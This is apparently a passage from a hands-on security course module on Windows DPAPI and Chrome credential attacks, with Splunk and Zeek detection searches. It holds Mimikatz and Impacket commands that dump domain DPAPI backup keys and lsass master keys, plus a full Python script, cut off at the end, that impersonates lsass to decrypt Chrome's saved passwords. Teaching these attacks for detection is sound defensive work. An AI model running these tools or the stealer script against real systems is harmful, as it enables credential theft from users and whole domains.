According to [Microsoft's documentation on MS-BKRP](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-bkrp/b9074a95-88d6-4667-a54e-92e417f71378):

> _"The BackupKey Remote Protocol provides a method of protecting a secret value so that the value can be stored in a potentially insecure location, while still being recoverable by an authorized user. The protocol does this by encrypting the secret with the assistance of a server, in a process known as wrapping. When an authorized user wants to access the secret, the user authenticates to the server and submits the wrapped data to the server. The server then extracts the original secret in a process known as unwrapping, and returns it to the user."_

```c
BOOL kull_m_rpc_bkrp_generic(LPCWSTR NetworkAddr, const GUID * pGuid, PVOID DataIn, DWORD dwDataIn, PVOID *pDataOut, DWORD *pdwDataOut)
{
	BOOL status = FALSE;
	RPC_BINDING_HANDLE hBinding;
	NET_API_STATUS netStatus;
	PBYTE out = NULL;
	*pDataOut = NULL;
	*pdwDataOut = 0;
	if(kull_m_rpc_bkrp_createBinding(NetworkAddr, &hBinding))
	{
		RpcTryExcept
		{
			netStatus = BackuprKey(hBinding, (GUID *) pGuid, (PBYTE) DataIn, dwDataIn, &out, pdwDataOut, 0);
			if(status = (netStatus == 0))
			{
				if(*pDataOut = LocalAlloc(LPTR, *pdwDataOut))
					RtlCopyMemory(*pDataOut, out, *pdwDataOut);
				MIDL_user_free(out);
			}
			else PRINT_ERROR(L"BackuprKey: 0x%08x (%u)\n", netStatus, netStatus);
		}
		RpcExcept(RPC_EXCEPTION)
			PRINT_ERROR(L"RPC Exception: 0x%08x (%u)\n", RpcExceptionCode(), RpcExceptionCode());
		RpcEndExcept
			kull_m_rpc_deleteBinding(&hBinding);
	}
	return status;
}
```

---
## Impacket - `dpapi.py`

Impacket’s [dpapi.py](https://github.com/fortra/impacket/blob/master/examples/dpapi.py) provides helper functions to decrypt master keys, Credential Manager blobs, and Vault data. It supports multiple methods for decrypting master keys:

* Derive a key from the user’s password to decrypt a master key.  
* Use the user’s password or NT hash to perform a BackupKey RPC call, similar to Mimikatz.  
* Extract the `DPAPI_SYSTEM` LSA secret from `SYSTEM` and `SECURITY` hive dumps to decrypt machine master keys.

Here is an example that uses the user’s password to decrypt a master key.

```shell
C:\Users\Administrator\Desktop>python impacket-master\examples\dpapi.py masterkey -file C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-1635562852-2158749973-1976742013-500\d7ca5619-6d83-421b-bd7b-dffe19beb98e -password "Passw0rd!" -sid "S-1-5-21-1635562852-2158749973-1976742013-500"
Impacket v0.12.0.dev1 - Copyright 2023 Fortra

[MASTERKEYFILE]
Version     :        2 (2)
Guid        : d7ca5619-6d83-421b-bd7b-dffe19beb98e
Flags       :        0 (0)
Policy      :        0 (0)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

Decrypted key with User Key (MD4 protected)
Decrypted key: 0xe3297a7df8ed7274199c4bdc309379540f1b2b562c1511552015fe07e021a8bb127ac140f293cb3ace4f8a296c47f03b1079a58f470741c039bb194d37c431f7
```

### DPAPI Backup Keys

With Domain Admin privileges, it is possible to dump the domain DPAPI backup keys. These can be used to decrypt any user's master key in the domain.

```shell
C:\Users\Administrator\Desktop>python impacket-master\examples\dpapi.py backupkeys --export -t CORP/Administrator@172.16.118.18 -hashes fc525c9683e8fe067095ba2ddc971889:fc525c9683e8fe067095ba2ddc971889

Impacket v0.12.0.dev1 - Copyright 2023 Fortra
```

The `dpapi.py backupkeys` command retrieves `G$BCKUPKEY` secrets from the Domain Controller.

```shell
C:\Users\Administrator\Desktop>dir G$*

 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\Users\Administrator\Desktop

04/16/2026  08:50 AM               748 G$BCKUPKEY_3637DD1B-72FB-4FC0-93D2-0B1770212A51.der
04/16/2026  08:50 AM             1,196 G$BCKUPKEY_3637DD1B-72FB-4FC0-93D2-0B1770212A51.pvk
04/16/2026  08:50 AM               256 G$BCKUPKEY_C8F39261-7EDA-4A8E-B514-90E56F2527D9.key
               3 File(s)          2,200 bytes
               0 Dir(s)  20,472,107,008 bytes free
```

You can then use `G$BCKUPKEY_*.pvk` with the `masterkey` action to decrypt a master key file.

```shell
C:\Users\Administrator\Desktop>python impacket-master\examples\dpapi.py masterkey -file C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-1635562852-2158749973-1976742013-500\d7ca5619-6d83-421b-bd7b-dffe19beb98e -pvk G$BCKUPKEY_3637DD1B-72FB-4FC0-93D2-0B1770212A51.pvk

Impacket v0.12.0.dev1 - Copyright 2023 Fortra

[MASTERKEYFILE]
Version     :        2 (2)
Guid        : d7ca5619-6d83-421b-bd7b-dffe19beb98e
Flags       :        0 (0)
Policy      :        0 (0)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

Decrypted key with domain backup key provided
Decrypted key: 0xe3297a7df8ed7274199c4bdc309379540f1b2b562c1511552015fe07e021a8bb127ac140f293cb3ace4f8a296c47f03b1079a58f470741c039bb194d37c431f7
```

Impacket `dpapi.py` has a simple entry point: it instantiates the `DPAPI` class and calls its `run` method.

```python
# <SNIP>

try:
    executer = DPAPI(options)
    executer.run()
except Exception as e:
    if logging.getLogger().level == logging.DEBUG:
        import traceback
        traceback.print_exc()
    print('ERROR: %s' % str(e))
```

The [run](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/examples/dpapi.py#L94) method dispatches all `dpapi.py` subcommands. For `backupkeys`, it first validates the target parameters (domain, credentials, and Domain Controller address), then establishes an SMB connection, and finally connects to the LSA Domain Policy RPC interface using [`dce.bind(lsad.MSRPC_UUID_LSAD)`](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/examples/dpapi.py#L336).

```python
# <SNIP>

elif self.options.action.upper() == 'BACKUPKEYS':
    domain, username, password, address = parse_target(self.options.target)

    if password == '' and username != '' and self.options.hashes is None and self.options.no_pass is False and self.options.aesKey is None:
        from getpass import getpass
        password = getpass ("Password:")
    if self.options.hashes is not None:
        lmhash, nthash = self.options.hashes.split(':')
    else:
        lmhash, nthash = '',''
    connection = SMBConnection(address, address)
    if self.options.k:
        connection.kerberosLogin(username, password, domain, lmhash, nthash, self.options.aesKey)
    else:
        connection.login(username, password, domain, lmhash=lmhash, nthash=nthash)

    rpctransport = transport.DCERPCTransportFactory(r'ncacn_np:445[\pipe\lsarpc]')
    rpctransport.set_smb_connection(connection)
    dce = rpctransport.get_dce_rpc()
    if self.options.k:
        dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)
    try:
        dce.connect()
        dce.bind(lsad.MSRPC_UUID_LSAD)
    except transport.DCERPCException as e:
        raise e

# <SNIP>
```

After that, `backupkeys` issues an [LsarOpenPolicy2](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-lsad/9456a963-7c21-4710-af77-d0a2f5a72d6b) call with the `POLICY_GET_PRIVATE_INFORMATION` access right to obtain a policy handle.

According to Microsoft's documentation on `POLICY_GET_PRIVATE_INFORMATION`:

> _"This access type is needed to view sensitive information, such as the names of accounts established for trusted domain relationships."_

With the policy handle, `backupkeys` calls [LsarRetrievePrivateData](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/examples/dpapi.py#L342) to retrieve `G$BCKUPKEY_PREFERRED` and `G$BCKUPKEY_P` (legacy) information, and then resolves the actual `G$BCKUPKEY_<GUID>` secret.

```python
# <SNIP>

resp = lsad.hLsarOpenPolicy2(dce, lsad.POLICY_GET_PRIVATE_INFORMATION)
for keyname in ("G$BCKUPKEY_PREFERRED", "G$BCKUPKEY_P"):
    buffer = crypto.decryptSecret(connection.getSessionKey(), lsad.hLsarRetrievePrivateData(dce,
                                  resp['PolicyHandle'], keyname))
    guid = bin_to_string(buffer)
    name = "G$BCKUPKEY_{}".format(guid)
    secret = crypto.decryptSecret(connection.getSessionKey(), lsad.hLsarRetrievePrivateData(dce,
                                  resp['PolicyHandle'], name))
    keyVersion = struct.unpack('<L', secret[:4])[0]

# <SNIP>
```

If `--export` is specified, the legacy `G$BCKUPKEY_P` key, the preferred PVK private key, and the corresponding DER certificate are [written to disk](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/examples/dpapi.py#L380).

```python
# <SNIP>

if keyVersion == 1:  # legacy key
    backup_key = P_BACKUP_KEY(secret)
    backupkey = backup_key['Data']
    if self.options.export:
        logging.debug("Exporting key to file {}".format(name + ".key"))
        open(name + ".key", 'wb').write(backupkey)
    else:
        print("Legacy key:")
        print("0x%s" % hexlify(backupkey).decode('latin-1'))
        print("\n")

elif keyVersion == 2:  # preferred key
    backup_key = PREFERRED_BACKUP_KEY(secret)
    pvk = backup_key['Data'][:backup_key['KeyLength']]
    cert = backup_key['Data'][backup_key['KeyLength']:backup_key['KeyLength'] + backup_key['CertificateLength']]

    # build pvk header (PVK_MAGIC, PVK_FILE_VERSION_0, KeySpec, PVK_NO_ENCRYPT, 0, cbPvk)
    header = PVK_FILE_HDR()
    header['dwMagic'] = 0xb0b5f11e
    header['dwVersion'] = 0
    header['dwKeySpec'] = 1
    header['dwEncryptType'] = 0
    header['cbEncryptData'] = 0
    header['cbPvk'] = backup_key['KeyLength']
    backupkey_pvk = header.getData() + pvk  # pvk blob

    backupkey = backupkey_pvk
    if self.options.export:
        logging.debug("Exporting certificate to file {}".format(name + ".der"))
        open(name + ".der", 'wb').write(cert)
        logging.debug("Exporting private key to file {}".format(name + ".pvk"))
        open(name + ".pvk", 'wb').write(backupkey)
    else:
        print("Preferred key:")
        header.dump()
        print("PRIVATEKEYBLOB:{%s}" % (hexlify(backupkey).decode('latin-1')))
        print("\n")


# <SNIP>
```


# Windows Credential Manager / DPAPI Attacks Detection
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point to the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>On the test VM, the compiled sample program and tools are located at the following paths:</u>

- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`
- **mimikatz.exe**: `C:\Users\Administrator\Desktop\mimikatz_trunk\x64\mimikatz.exe`

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">You can start the Splunk daemon with the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>.</p>
    </div>
</div>

---

Detecting abuse of Windows Credential Manager and DPAPI can be difficult, but effective detections can still be built by monitoring access to sensitive files through ACL-based auditing and Windows Event Logs.

#### DPAPI Audit Security Logs

It is important to understand that DPAPI operations are not handled entirely within the calling process. When an application calls `CryptProtectData` or `CryptUnprotectData`, the request is forwarded over a local RPC channel to the Local Security Authority (LSA). The LSA then performs the cryptographic operation through CryptoAPI components in `Crypt32.dll` under the LSA security context. This design is intentional because it allows Windows to generate consistent audit events for DPAPI activity.

Because of this, you can enable the [Audit DPAPI Activity](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-dpapi-activity) policy (`Computer Configuration->Windows Settings->Security Settings->Advanced Audit Policy Configuration->Audit Policy->Detailed Tracking->Audit DPAPI Activity`) to generate Security audit events whenever data is protected or unprotected through DPAPI.

![](images/module-342-055.png)

The following table summarizes the Windows Security Event IDs generated when **Audit DPAPI Activity** is enabled.

Event ID	Description
4692	Backup of a data protection master key was attempted.
4693	Recovery of a data protection master key was attempted.
4694	Protection of auditable protected data was attempted.
4695	Unprotection of auditable protected data was attempted.

In practice, the most useful event is Event ID `4695`. This event is generated when DPAPI `CryptUnprotectData()` is used to unprotect auditable data that was originally protected with `CryptProtectData()` while the `CRYPTPROTECT_AUDIT` flag (`dwFlags`) was enabled.

![](images/module-342-054.png)

However, Event ID `4695` does not include process context, which makes it difficult to reliably distinguish legitimate application behavior from malicious activity when used alone.

#### Microsoft-Windows-Crypto-DPAPI ETW

Another native Windows data source for DPAPI monitoring is the `Microsoft-Windows-Crypto-DPAPI` ETW Debug log. `DPAPIDefInformationEvent` is generated for every `SPCryptProtect` and `SPCryptUnprotect` operation, which means this channel can be very noisy depending on the environment.

![](images/module-342-053.png)

The `Microsoft-Windows-Crypto-DPAPI` provider also includes `CallerProcess` information, which can be correlated with process creation telemetry to identify the process performing DPAPI operations.

![](images/module-342-052.png)

#### DPAPI File Access

Because `ACADEMY-CATA-CREDACCESS1` is a domain controller, you must first enable File System access auditing in `gpmc.msc`:

![](images/module-342-050.png)

Then run `gpupdate /force` on the system.

As with registry access auditing, you can enable the Audit File System policy and apply auditing ACLs to log access to DPAPI-related folders such as `Credentials`, `Protect`, and `Vault`. In practice, `4663` is usually more useful than `4656` because it records the attempted access to the object rather than only the initial handle request.

![](images/module-342-051.png)

The following search detects access to DPAPI-related files using EventCode `4663` while excluding common benign access from `lsass.exe`.

```spl
index=main source="WinEventLog:Security" EventCode=4663
(
    Object_Name="*\\Users\\*\\AppData\\Roaming\\Microsoft\\Protect\\*" OR
    Object_Name="*\\Users\\*\\AppData\\Local\\Microsoft\\Credentials\\*" OR
    Object_Name="*\\Users\\*\\AppData\\Local\\Microsoft\\Vault\\*"
)
Process_Name!="C:\\Windows\\System32\\lsass.exe"
| table _time, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Accesses, Object_Name, Object_Type
```

![](images/module-342-056.png)

You can test credential file parsing by running the following Mimikatz command against an encrypted credential file.

```shell
C:\> C:\Users\Administrator\Desktop\Tools\mimikatz\x64\mimikatz.exe
mimikatz # dpapi::cred /in:C:\Users\Administrator\AppData\Local\Microsoft\Credentials\DFBE70A7E5CC19A398EBF1B96859CE5D
```

The following search is intended to detect access to Chrome `Local State` (which contains the Chrome encryption key) and `Login Data` (which stores saved credentials) using EventCode `4663`. The `Login Data` path is broadened to include profile directories beyond just `Default`. Note, however, that the system is running a Chrome version later than Chrome 127, so an attacker must perform additional steps to decrypt Chrome secrets.

```spl
index=main source="WinEventLog:Security" EventCode=4663
(
    Object_Name="*\\Users\\*\\AppData\\Local\\Google\\Chrome\\User Data\\Local State" OR
    Object_Name="*\\Users\\*\\AppData\\Local\\Google\\Chrome\\User Data\\*\\Login Data"
)
| table _time, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Accesses, Object_Name, Object_Type
```

![](images/module-342-057.png)

#### Mimikatz `sekurlsa::dpapi`

Mimikatz `sekurlsa::dpapi` extracts DPAPI master keys for each logon session from `lsass.exe` memory. This can be detected through Sysmon Event ID `10` (`ProcessAccess`). In practice, it is helpful to focus on access to `lsass.exe` and review the requesting process together with the granted access mask.

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=10 TargetImage="*\\lsass.exe"
| table _time, Computer, SourceUser, SourceImage, SourceProcessId, TargetImage, TargetProcessId, GrantedAccess
```

![](images/module-342-058.png)

You can test this behavior with Mimikatz by running the commands below to extract DPAPI master keys from `lsass.exe` memory.

```shell
mimikatz # privilege::debug 

mimikatz # sekurlsa::dpapi
```

#### Microsoft BackupKey Remote Protocol

With Zeek, you can detect RPC calls to the MS-BKRP service. For DPAPI backup key activity, you typically want to identify either a `BackupKey` RPC call, decoded by Zeek as `bkrp_BackupKey`, or a sequence of `LsarOpenPolicy*` and `LsarRetrievePrivateData` RPC calls.

```spl
index="zeek" (operation=bkrp_BackupKey OR operation IN (LsarOpenPolicy*,LsarRetrievePrivateData))
| table _time, src_ip, dest_ip, dest_port, endpoint, named_pipe, operation
```

![](images/module-342-060.png)

When DPAPI backup keys are retrieved from a Domain Controller, Windows also generates Security Event ID `4662` for the `G$BCKUPKEY` query operation, which can be used as an additional detection signal.

![](images/module-342-059.png)

You can test this activity by using the Mimikatz commands below.

```shell
mimikatz # dpapi::masterkey /in:C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-1635562852-2158749973-1976742013-500\a4842cf5-8d86-4488-a1f3-acfb5acb52a9 /rpc
```

```shell
mimikatz # lsadump::backupkeys /export /system:dc01.corp.local
```


# Browser-Stored Credentials Attacks
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **chrome_v20_login_decryptor.py**: `C:\Users\Administrator\Desktop\v20_decrypt\chrome_v20_login_decryptor.py`
- **OleViewDotNet.exe**: `C:\Users\Administrator\Desktop\OleViewDotNet\OleViewDotNet.exe`
- **chromelevator_x64.exe**: `C:\Users\Administrator\Desktop\v20_decrypt\chrome-injector-v0.20.0\chromelevator_x64.exe`

---

## App Bound Protection

Prior to [Chrome 127](https://developer.chrome.com/release-notes/127?hl=en), cookies and saved passwords were protected with a single user-level DPAPI layer. Any process running under the same user account could decrypt them, which made cookie theft trivial for any malware that did not require elevated privileges.

Chrome version 127, released on July 30, 2024, introduced App-Bound encryption on Windows. According to Google, this feature is intended to protect sensitive browser data from infostealers as long as the malicious program is not running with higher privileges than `chrome.exe`, meaning the malicious program is not executed with administrator rights.

![alt text](images/module-342-061.png)

Chrome’s App-Bound encryption on Windows introduces a split design in which `chrome.exe` (running as the logged-on user) cannot directly unwrap the secret used to decrypt sensitive data such as cookies, so it requests the key through IPC from an elevated Windows service, i.e., `elevation_service.exe` running as `SYSTEM`. The service enforces a privilege boundary by first verifying that the caller is the legitimate Google Chrome application, typically by validating the requesting process's identity and code signature, and it denies access when the requester is not Chrome, including malware. If the verification succeeds, the service performs the decryption step using DPAPI material available only in the `SYSTEM` context, together with user-scoped protection, then returns the resulting key material to Chrome. Chrome stores this key in memory in an encrypted form and uses it to access data that remains encrypted at rest on disk, so malware running without the correct identity and without elevated privileges cannot simply read the encrypted data files or dump a usable key from Chrome’s memory.

### App-Bound Encryption Layers

#### First Encryption Layer

The **first encryption layer** is SYSTEM's DPAPI. The key blob is first protected using Windows DPAPI in the `SYSTEM` (LocalSystem) security context. This means the blob is cryptographically tied to the machine and to the `SYSTEM` account’s DPAPI master keys, so only a process running as `SYSTEM` can successfully decrypt it. A regular user-mode process, even if it runs under the same user profile as Chrome, cannot unwrap this first layer because it does not have access to the `SYSTEM` DPAPI secrets.

Since `chrome.exe` typically runs under a standard user token, it cannot decrypt the SYSTEM-protected blob directly. Instead, Chrome delegates this step to its elevation component, `elevation_service.exe`, which runs as a Windows service under `SYSTEM`. 

```powershell
PS C:\Users\Administrator\Desktop\mimikatz_trunk\x64> Get-CimInstance Win32_Service -Filter "Name='GoogleChromeElevationService'" | Select-Object Name, DisplayName, State, StartMode, StartName


Name        : GoogleChromeElevationService
DisplayName : Google Chrome Elevation Service (GoogleChromeElevationService)
State       : Stopped
StartMode   : Manual
StartName   : LocalSystem

```

Chrome sends the encrypted blob to the elevation service over a COM channel by calling the `DecryptData` method exposed by the `IElevator2Chrome` interface. Using `OleViewDotNet`, you can inspect the COM interface that Chrome uses, namely `IElevator2Chrome`, to communicate with the elevation service. In the tool, navigate to **Registry -> Local Services**, search for **Google Chrome Elevation Service**, then right-click the interface and select **View Type Library**.

```
[Guid("1bf5208b-295f-4992-b5f4-3a9bb6494838")]
interface IElevator2Chrome
{
   /* Methods */
   void RunRecoveryCRXElevated(string crx_path, string browser_appid, string browser_version, string session_id, uint caller_proc_id, [Out] UInt64& proc_handle);
   void EncryptData(ProtectionLevel protection_level, string plaintext, [Out] String& ciphertext, [Out] UInt32& last_error);
   void DecryptData(string ciphertext, [Out] String& plaintext, [Out] UInt32& last_error);
   void RunIsolatedChrome(uint flags, string command_line, [Out] String& log, [Out] UInt64& proc_handle, [Out] UInt32& last_error);
   void AcceptInvitation(string server_name);
}
```

Before performing any decryption, the service validates the request, then checks that the calling process path matches `C:\Program Files\Google\Chrome\Application\chrome.exe` and verifies its code signature. Only after these checks succeed does the service call DPAPI to decrypt the blob and return the intermediate key material back to Chrome.

#### Second Encryption Layer

The **second encryption layer** is a user-scoped DPAPI wrap applied **after** the `SYSTEM` service has removed the first protection layer. Once `elevation_service.exe` decrypts the SYSTEM-protected blob and produces the intermediate key material, that intermediate result is **re-encrypted using DPAPI under the current user context**. This binds the data to the user’s DPAPI master keys stored under that user profile, so only that same Windows user can decrypt it later via `CryptUnprotectData` when Chrome needs it.

The goal of this second layer is **cross-user isolation**: even if an attacker manages to run as `SYSTEM` in another logon session or targets a different user profile on the same machine, they still cannot decrypt the user-bound layer without access to that specific user’s DPAPI secrets. In other words, the first layer restricts decryption to `SYSTEM`, and the second layer ensures that the result is still tied to the intended Windows user account rather than being universally usable by `SYSTEM` across all users.


In the current section, we will focus specifically on techniques for extracting and decrypting App-Bound protected passwords from Google Chrome, along with the detection opportunities they create.

---
## Administrative Rights: SeDebugPrivilege & SYSTEM-level Impersonation

The first method we will cover assumes the attacker already has local administrator privileges. Later, we will look at other password extraction and decryption techniques that require fewer permissions.

Instead of going through `elevation_service.exe`, the following script operates in three main stages. First, it escalates privileges by impersonating the `lsass.exe` process (Local Security Authority Subsystem Service), which runs as `NT AUTHORITY\SYSTEM`. It enables `SeDebugPrivilege`, locates the `lsass.exe` process, duplicates its access token, and impersonates it. It then reads Chrome’s `Local State` file to extract `app_bound_encrypted_key`, strips the `APPB` prefix, and performs a double `DPAPI` unwrapping by decrypting first with SYSTEM-scoped `DPAPI`, then with user-scoped `DPAPI`:

```python
# <SNIP>

    # Decrypt with SYSTEM DPAPI
    with impersonate_lsass():
        key_blob_system_decrypted = windows.crypto.dpapi.unprotect(key_blob_encrypted)

    # Decrypt with user DPAPI
    key_blob_user_decrypted = windows.crypto.dpapi.unprotect(key_blob_system_decrypted)

# <SNIP>
```

Next, the script decrypts the resulting key blob by parsing its proprietary format. The blob is structured as: `[header_len (4B)][header][content_len (4B)][flag (1B)][iv (12B)][ciphertext (32B)][tag (16B)]`, with an additional `encrypted_aes_key (32B)` field placed before the IV when `flag = 3`. The decryption logic depends on the flag value (1, 2, or 3). For flags 1 and 2 (older versions), the script falls back to hardcoded AES and ChaCha20 keys, respectively. For flag 3 (the most recent), the AES key is protected using `CNG` (Cryptography Next Generation). The script calls [NCryptDecrypt](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptdecrypt) while keeping the SYSTEM impersonation context to decrypt that key, then XORs the result with a fixed key (`CCF8A1...`), a constant embedded in the Chrome binary used as additional obfuscation, to derive the **v20 master key**.

Finally, the script extracts Chrome’s SQLite password database (`Login Data`), copies it to a temporary directory to avoid file locks, and filters entries that start with the `v20` prefix. This prefix indicates the following layout: `b"v20"` (3 bytes) + IV (12 bytes) + ciphertext (variable) + tag (16 bytes). The script removes the first 3 bytes, extracts the IV, ciphertext, and tag, and then decrypts each password using AES-GCM with the recovered master key.


<details close>
  <summary><b>Click here to view the full <code>chrome_v20_login_decryptor.py</code> script</b></summary>

```python
import os
import io
import shutil
import json
import struct
import ctypes
import sqlite3
import pathlib
import binascii
from contextlib import contextmanager
import tempfile

import windows
import windows.crypto
import windows.generated_def as gdef

from cryptography.hazmat.primitives.ciphers.aead import AESGCM, ChaCha20Poly1305

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

@contextmanager
def impersonate_lsass():
    """impersonate lsass.exe to get SYSTEM privilege"""
    original_token = windows.current_thread.token
    try:
        windows.current_process.token.enable_privilege("SeDebugPrivilege")
        proc = next(p for p in windows.system.processes if p.name == "lsass.exe")
        lsass_token = proc.token
        impersonation_token = lsass_token.duplicate(
            type=gdef.TokenImpersonation,
            impersonation_level=gdef.SecurityImpersonation
        )
        windows.current_thread.token = impersonation_token
        yield
    finally:
        windows.current_thread.token = original_token

def parse_key_blob(blob_data: bytes) -> dict:
    buffer = io.BytesIO(blob_data)
    parsed_data = {}

    header_len = struct.unpack('<I', buffer.read(4))[0]
    parsed_data['header'] = buffer.read(header_len)
    content_len = struct.unpack('<I', buffer.read(4))[0]
    assert header_len + content_len + 8 == len(blob_data)
    
    parsed_data['flag'] = buffer.read(1)[0]
    
    if parsed_data['flag'] == 1 or parsed_data['flag'] == 2:
        # [flag|iv|ciphertext|tag] decrypted_blob
        # [1byte|12bytes|32bytes|16bytes]
        parsed_data['iv'] = buffer.read(12)
        parsed_data['ciphertext'] = buffer.read(32)
        parsed_data['tag'] = buffer.read(16)
    elif parsed_data['flag'] == 3:
        # [flag|encrypted_aes_key|iv|ciphertext|tag] decrypted_blob
        # [1byte|32bytes|12bytes|32bytes|16bytes]
        parsed_data['encrypted_aes_key'] = buffer.read(32)
        parsed_data['iv'] = buffer.read(12)
        parsed_data['ciphertext'] = buffer.read(32)
        parsed_data['tag'] = buffer.read(16)
    else:
        raise ValueError(f"Unsupported flag: {parsed_data['flag']}")

    return parsed_data

def decrypt_with_cng(input_data):
    ncrypt = ctypes.windll.NCRYPT
    hProvider = gdef.NCRYPT_PROV_HANDLE()
    provider_name = "Microsoft Software Key Storage Provider"
    status = ncrypt.NCryptOpenStorageProvider(ctypes.byref(hProvider), provider_name, 0)
    assert status == 0, f"NCryptOpenStorageProvider failed with status {status}"

    hKey = gdef.NCRYPT_KEY_HANDLE()
    key_name = "Google Chromekey1"
    status = ncrypt.NCryptOpenKey(hProvider, ctypes.byref(hKey), key_name, 0, 0)
    assert status == 0, f"NCryptOpenKey failed with status {status}"

    pcbResult = gdef.DWORD(0)
    input_buffer = (ctypes.c_ubyte * len(input_data)).from_buffer_copy(input_data)

    status = ncrypt.NCryptDecrypt(
        hKey,
        input_buffer,
        len(input_buffer),
        None,
        None,
        0,
        ctypes.byref(pcbResult),
        0x40   # NCRYPT_SILENT_FLAG
    )
    assert status == 0, f"1st NCryptDecrypt failed with status {status}"

    buffer_size = pcbResult.value
    output_buffer = (ctypes.c_ubyte * pcbResult.value)()

    status = ncrypt.NCryptDecrypt(
        hKey,
        input_buffer,
        len(input_buffer),
        None,
        output_buffer,
        buffer_size,
        ctypes.byref(pcbResult),
        0x40   # NCRYPT_SILENT_FLAG
    )
    assert status == 0, f"2nd NCryptDecrypt failed with status {status}"

    ncrypt.NCryptFreeObject(hKey)
    ncrypt.NCryptFreeObject(hProvider)

    return bytes(output_buffer[:pcbResult.value])

def byte_xor(ba1, ba2):
    return bytes([_a ^ _b for _a, _b in zip(ba1, ba2)])

def derive_v20_master_key(parsed_data: dict) -> bytes:
    if parsed_data['flag'] == 1:
        aes_key = bytes.fromhex("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787")
        cipher = AESGCM(aes_key)

    elif parsed_data['flag'] == 2:
        chacha20_key = bytes.fromhex("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660")
        cipher = ChaCha20Poly1305(chacha20_key)

    elif parsed_data['flag'] == 3:
        xor_key = bytes.fromhex("CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390")
        with impersonate_lsass():
            decrypted_aes_key = decrypt_with_cng(parsed_data['encrypted_aes_key'])
        xored_aes_key = byte_xor(decrypted_aes_key, xor_key)
        cipher = AESGCM(xored_aes_key)

    return cipher.decrypt(parsed_data['iv'], parsed_data['ciphertext'] + parsed_data['tag'], None)

def main():
    # chrome data path
    user_profile = os.environ['USERPROFILE']
    local_state_path = rf"{user_profile}\AppData\Local\Google\Chrome\User Data\Local State"
    cookie_db_path = rf"{user_profile}\AppData\Local\Google\Chrome\User Data\Default\Login Data"
   
    # Read Local State
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = json.load(f)

    app_bound_encrypted_key = local_state["os_crypt"]["app_bound_encrypted_key"]
    assert(binascii.a2b_base64(app_bound_encrypted_key)[:4] == b"APPB")
    key_blob_encrypted = binascii.a2b_base64(app_bound_encrypted_key)[4:]
    
    # Decrypt with SYSTEM DPAPI
    with impersonate_lsass():
        key_blob_system_decrypted = windows.crypto.dpapi.unprotect(key_blob_encrypted)

    # Decrypt with user DPAPI
    key_blob_user_decrypted = windows.crypto.dpapi.unprotect(key_blob_system_decrypted)
    
    # Parse key blob
    parsed_data = parse_key_blob(key_blob_user_decrypted)
    v20_master_key = derive_v20_master_key(parsed_data)

    # v20 key decrypt demo
    # fetch all v20 cookies
    with tempfile.TemporaryDirectory() as temp_dir:
        temp_db_path = os.path.join(temp_dir, "TempCookies")
        try:
            shutil.copy2(cookie_db_path, temp_db_path)

            con = sqlite3.connect(pathlib.Path(temp_db_path).as_uri() + "?mode=ro", uri=True)
            cur = con.cursor()
            r = cur.execute("SELECT origin_url, username_value, CAST(password_value AS BLOB) from logins;")
            cookies = cur.fetchall()
            cookies_v20 = [c for c in cookies if c[2][:3] == b"v20"]
            con.close()

            # decrypt v20 cookie with AES256GCM
            # [flag|iv|ciphertext|tag] encrypted_value
            # [3bytes|12bytes|variable|16bytes]
            
            def decrypt_cookie_v20(cookie_cipher, encrypted_value):
                cookie_iv = encrypted_value[3:3+12]
                encrypted_cookie = encrypted_value[3+12:-16]
                cookie_tag = encrypted_value[-16:]
                decrypted_cookie = cookie_cipher.decrypt(cookie_iv, encrypted_cookie + cookie_tag, None)
                return decrypted_cookie.decode('utf-8')

            cookie_cipher = AESGCM(v20_master_key)
            for c in cookies_v20:
                print(f"URL: {c[0]} | User: {c[1]} | Pass: {decrypt_cookie_v20(cookie_cipher, c[2])}")

        except PermissionError as e:
